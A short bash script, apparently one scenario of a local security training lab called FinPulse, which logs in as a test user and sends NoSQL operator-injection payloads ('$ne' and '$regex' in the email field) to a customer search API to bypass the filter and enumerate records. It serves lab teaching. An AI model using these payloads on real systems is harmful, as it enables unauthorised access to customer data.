#!/usr/bin/env bash
# S5 – NoSQL operator injection
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
ALICE=$(login "$ALICE_EMAIL" "$ALICE_PW")
show curl -s -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"email":"billing@contoso.example"}'
show curl -i -s -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"email":{"$ne":null}}'
show curl -i -s -X POST "$BASE/api/v1/customers/search" -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"email":{"$regex":"^b"}}'
